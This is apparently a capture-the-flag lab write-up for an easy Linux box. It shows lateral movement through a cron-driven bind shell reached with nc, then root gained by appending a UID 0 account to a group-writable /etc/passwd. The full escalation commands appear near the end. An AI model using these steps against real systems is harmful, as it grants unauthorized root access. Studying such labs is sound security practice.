* **Difficulty**: Easy
* **Categories**: Weak File Permissions
* **Description**: An exploit chain featuring lateral movement to another user who can write to /etc/passwd.
* **Author**: malwaredetective

After logging into the box, you’ll find a letter in your home directory:

```bash
hacker@root-crawler-level-4:~$ cat letter.txt
I've managed to setup a little bird on another users account.

It's a bind shell running on port 1337. It's setup on a timer to trigger once a minute.

Finish the job and get us root access on this box!

Good luck,

Master of Whisperers
```

Enumerating for cron jobs, we identify that a user account named `george` is configured to execute `/home/george/.scripts/backdoor.sh` once a minute.

```bash
hacker@root-crawler-level-4:~$ cat /etc/crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
* * * * * george /bin/bash /home/george/.scripts/backdoor.sh &
```

Checking for active network connections, we confirm that the localhost is listening on port `1337`.

```bash
hacker@root-crawler-level-4:~$ netstat -naop
(No info could be read for "-p": geteuid()=1001 but you should be root.)
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name     Timer
tcp        0      0 0.0.0.0:1337            0.0.0.0:*               LISTEN      -                    off (0.00/0/0)
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                    off (0.00/0/0)
tcp        0    328 172.17.0.2:22           172.17.0.1:39002        ESTABLISHED -                    on (0.04/0/0)
tcp6       0      0 :::22                   :::*                    LISTEN      -                    off (0.00/0/0)
Active UNIX domain sockets (servers and established)
Proto RefCnt Flags       Type       State         I-Node   PID/Program name     Path
unix  3      [ ]         STREAM     CONNECTED     89204    -
unix  2      [ ]         STREAM     CONNECTED     89176    -
unix  3      [ ]         STREAM     CONNECTED     89203    -
```

As instructed, lets try connecting to the bind shell with `nc`. We successfully connect and now have a shell as `george`. He also appears to be a member of a custom group named `editors`. 

```bash
hacker@root-crawler-level-4:~$ nc localhost 1337
george@root-crawler-level-4:~$ id
id
uid=1002(george) gid=1002(george) groups=1002(george),1003(editors)
```

We see a file in his home directory named `the-winds-of-winter.md`! Let's try enumerating it to get a sneak peak of his newest book ...

```bash
george@root-crawler-level-4:~$ cat the-winds-of-winter.md
cat the-winds-of-winter.md
# The Winds of Winter

**TO DO**: Write a book ...

By GRRM
```

Next, we create a search to identify what files/folders the custom `editors` group owns: 

```bash
george@root-crawler-level-4:~$ find / -group editors 2> /dev/null
find / -group editors 2> /dev/null
/etc/passwd
```

```bash
george@root-crawler-level-4:~$ ls -la /etc/passwd
ls -la /etc/passwd
-rw-rw-r-- 1 root editors 1285 Jun 18 01:41 /etc/passwd
```

We discover that we have write access to `/etc/passwd`. This can be exploited to escalate our privileges. One method would be to simply overwrite the root users password. Another, would be to append a second root user to `/etc/passwd`. This is possible because Linux allows you to specify the same UID multiple time. 

1) Generate a password hash with `openssl`: `openssl passwd youknownothingjonsnow`
```bash
george@root-crawler-level-4:~$ openssl passwd youknownothingjonsnow
$1$ENUam9/x$ikqBAGX.m.joFdf5fPYv9/
```
2) Append our new root user to `/etc/passwd`:
```bash
echo 'newroot:$1$ENUam9/x$ikqBAGX.m.joFdf5fPYv9/:0:0:root:/root:/bin/bash' >> /etc/passwd
```

3) Log into the target with our new user account: `su newroot`:

```bash
george@root-crawler-level-4:~$ su newroot
Password: youknownothingjonsnow

root@root-crawler-level-4:/home/george# id
uid=0(root) gid=0(root) groups=0(root)
```

